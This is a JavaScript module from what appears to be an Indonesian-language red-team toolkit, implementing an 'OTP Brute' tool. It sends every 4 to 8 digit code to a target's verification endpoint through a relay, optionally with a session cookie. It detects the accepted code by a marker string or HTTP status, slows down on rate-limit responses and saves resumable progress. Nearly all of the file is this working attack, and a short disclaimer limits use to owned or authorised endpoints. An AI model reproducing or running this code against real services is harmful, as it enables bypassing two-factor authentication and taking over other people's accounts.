import { h as T } from '../../core.js';
import { csvSederhana, unduh } from '../../osint-net.js';

export const meta = {
  id: 'otp-brute',
  name: 'OTP Brute',
  cat: 'redteam',
  icon: '🔢',
  desc: 'Coba kode OTP 4-8 digit ke endpoint verifikasi sendiri, sadar rate-limit, bisa dilanjutkan.',
  keywords: 'otp,brute,kode,verifikasi,2fa,bruteforce,redteam,akun',
  since: '6.23.0',
  online: true,
};

/* Ruang 6 digit = 1.000.000. Realistis hanya kalau endpoint tidak membatasi.
   Karena itu: jeda dihormati, 429 memperlambat, progres disimpan supaya
   bisa dilanjutkan, dan berhenti begitu satu kode tembus. */

export function render(root) {
  const inUrl = T.input('url', 'https://target/api/verifikasi');
  const inBody = T.input('text', '{"kode":"{otp}","sesi":"ABC"}');
  inBody.value = '{"kode":"{otp}","sesi":"ABC"}';
  const inTipe = T.select([['json', 'JSON'], ['form', 'form-urlencoded']], 'json');
  const inCookie = T.input('text', 'cookie sesi (opsional)');
  const inPanjang = T.select([['4', '4 digit'], ['6', '6 digit'], ['8', '8 digit']], '6');
  const inMulai = T.input('number', 'mulai dari (default 0)');
  inMulai.value = '0';
  const inMaks = T.input('number', 'maks percobaan sekali jalan (500)');
  inMaks.value = '500';
  const inPenanda = T.input('text', 'kata yang muncul saat kode BENAR');
  const inStatus = T.input('number', 'atau status HTTP sukses (opsional)');
  const inJeda = T.input('number', 'jeda ms (300)');
  inJeda.value = '300';
  const inRelay = T.input('url', 'relay (wajib)');
  const status = T.el('<div class="hint" style="margin:6px 0 0;white-space:pre-line" aria-live="polite"></div>');
  const box = T.out();
  const btn = T.btn('Mulai brute', jalan, true);
  const btnStop = T.btn('Berhenti', () => { if (ctrl) ctrl.abort(); }, false, true);
  let ctrl = null;
  let hasil = null;

  function relay() {
    const v = inRelay.value.trim() || (localStorage.getItem('osint.relay') || '');
    return v ? v.replace(/\/+$/, '') : null;
  }

  function isiOtp(tpl, otp) {
    return inTipe.value === 'form'
      ? tpl.replace(/\{otp\}/g, otp)
      : tpl.replace(/\{otp\}/g, otp);
  }

  async function tembak(kode, sinyal) {
    const r = relay();
    if (!r) return null;
    const badan = isiOtp(inBody.value, kode);
    const u = r + '?url=' + encodeURIComponent(inUrl.value.trim())
      + '&method=POST&body=' + encodeURIComponent(badan)
      + (inCookie.value.trim() ? '&cookie=' + encodeURIComponent(inCookie.value.trim()) : '');
    const c = sinyal || new AbortController();
    const t = setTimeout(() => c.abort(), 18000);
    const kerja = (async () => {
      const res = await fetch(u, { signal: c.signal });
      return { status: res.status, teks: await res.text() };
    })();
    try {
      const h = await Promise.race([kerja, new Promise((_, tolak) => setTimeout(() => tolak(new Error('timeout')), 15000))]);
      clearTimeout(t);
      return h;
    } catch (e) {
      clearTimeout(t);
      return null;
    }
  }

  async function jalan() {
    if (!/\{otp\}/.test(inBody.value)) { T.notice(box, T.esc('Body harus memuat {otp} sebagai penanda posisi.'), 'error'); return; }
    if (!inPenanda.value.trim() && !inStatus.value) {
      T.notice(box, T.esc('Isi penanda sukses atau status sukses — tanpa itu hasil tidak bisa dinilai.'), 'error');
      return;
    }
    if (!relay()) { T.notice(box, T.esc('Isi relay dulu.'), 'error'); return; }
    try { localStorage.setItem('osint.relay', inRelay.value.trim()); } catch (e) { /* penuh */ }

    const panjang = Number(inPanjang.value);
    const total = Math.pow(10, panjang);
    let mulai = Math.max(0, Math.min(total - 1, Number(inMulai.value) || 0));
    const maks = Math.max(1, Math.min(5000, Number(inMaks.value) || 500));
    const jeda = Math.max(0, Number(inJeda.value) || 0);
    const penanda = inPenanda.value.trim();
    const statusSukses = Number(inStatus.value) || 0;

    btn.disabled = true;
    btnStop.disabled = false;
    T.hide(box);
    ctrl = new AbortController();
    hasil = [];
    let tembus = null;
    let n = 0;
    let rate = 0;

    try {
      for (let i = mulai; i < total && n < maks; i++) {
        if (ctrl.signal.aborted) break;
        const kode = String(i).padStart(panjang, '0');
        n++;
        status.textContent = 'Coba ' + kode + ' (' + n + '/' + maks + ') · rate ' + rate;
        const r = await tembak(kode, ctrl.signal);
        if (!r) { hasil.push({ kode, status: 0, kena: false, catatan: 'gagal' }); continue; }
        const kena = (statusSukses && r.status === statusSukses) || (penanda && (r.teks || '').includes(penanda));
        hasil.push({ kode, status: r.status, kena, catatan: '' });
        if (kena) { tembus = { kode, status: r.status }; break; }
        if (r.status === 429 || r.status === 503) { rate++; await new Promise((res) => setTimeout(res, Math.max(2000, jeda * 4))); }
        else if (jeda) await new Promise((res) => setTimeout(res, jeda));
      }

      const dicoba = hasil.length;
      T.show(box, '');
      box.appendChild(T.calcResult({
        big: tembus ? 'TEMBUS' : 'Belum tembus',
        label: tembus ? ('kode ' + tembus.kode + ' (HTTP ' + tembus.status + ')') : dicoba + ' kode dicoba',
        rows: [
          ['Ruang total', total.toLocaleString('id-ID') + ' kemungkinan'],
          ['Dicoba', String(dicoba)],
          ['Terakhir', hasil.length ? hasil[hasil.length - 1].kode : '-'],
          ['Kena rate limit', String(rate)],
          ['Lanjutan dari', String(mulai + dicoba)],
        ],
        explain: tembus
          ? 'Kode ' + tembus.kode + ' diterima. Kalau OTP punya masa berlaku pendek, ini hanya berguna bila sesi masih hidup saat dicoba.'
          : 'Belum ada yang cocok. Simpan angka "Lanjutan dari" dan isi ke kolom mulai supaya tidak mengulang dari nol.',
        note: 'Kalau endpoint membatasi 5 percobaan per menit, ruang 6 digit mustahil diselesaikan sekali jalan — tool ini jujur soal itu, bukan janji.',
      }));

      const t = T.el('<div style="margin-top:10px"></div>');
      t.innerHTML = hasil.slice(-30).map((h) => '<div style="display:flex;justify-content:space-between;padding:3px 0;border-bottom:1px solid var(--line);font-size:11.5px">'
        + '<span>' + T.esc(h.kode) + '</span><b style="color:' + (h.kena ? 'var(--ok)' : 'var(--mut)') + '">' + h.status + (h.kena ? ' ✅' : '') + '</b></div>').join('');
      box.appendChild(t);
      box.appendChild(T.row(T.btn('Unduh CSV', () => unduh(csvSederhana(['kode', 'status', 'kena'], hasil.map((h) => [h.kode, String(h.status), h.kena ? 'YA' : ''])), 'otp-brute.csv', 'text/csv'))));
      status.textContent = tembus ? 'TEMBUS: ' + tembus.kode : 'Selesai, belum tembus. Lanjut dari ' + (mulai + dicoba) + '.';
    } catch (e) {
      T.notice(box, T.esc('Gagal: ' + ((e && e.message) || 'tidak diketahui')), 'error');
      status.textContent = '';
    } finally {
      ctrl = null;
      btn.disabled = false;
      btnStop.disabled = true;
    }
  }

  let r = '';
  try { r = localStorage.getItem('osint.relay') || ''; } catch (e) { r = ''; }
  inRelay.value = r;

  root.appendChild(T.row(btn, btnStop));
  root.appendChild(status);
  root.appendChild(T.field('URL verifikasi', inUrl, 'Endpoint yang memeriksa OTP — bukan halaman kirim OTP.'));
  root.appendChild(T.field('Body', inBody, 'Pakai {otp} sebagai penanda posisi kode.'));
  root.appendChild(T.field('Format', inTipe, 'JSON atau form-urlencoded.'));
  root.appendChild(T.field('Cookie sesi', inCookie, 'Kalau verifikasi butuh sesi login.'));
  root.appendChild(T.field('Panjang kode', inPanjang, '4-8 digit.'));
  root.appendChild(T.field('Mulai dari', inMulai, '0 = dari awal. Isi angka lanjutan untuk melanjutkan.'));
  root.appendChild(T.field('Maks percobaan', inMaks, 'Per jalan. Jangan menghajar server.'));
  root.appendChild(T.field('Penanda sukses', inPenanda, 'Kata yang hanya muncul saat kode benar.'));
  root.appendChild(T.field('Status sukses', inStatus, 'Alternatif: kode HTTP saat benar (mis. 200).'));
  root.appendChild(T.field('Jeda ms', inJeda, 'Naikkan kalau target sensitif.'));
  root.appendChild(T.field('Relay', inRelay, 'Wajib.'));
  root.appendChild(box);
  root.appendChild(T.el('<p class="hint" style="margin-top:14px;line-height:1.6">Hanya untuk endpoint milik sendiri atau yang diizinkan. 429 otomatis memperlambat 4×. Progres bisa dilanjutkan dari kolom "Mulai dari".</p>'));
}
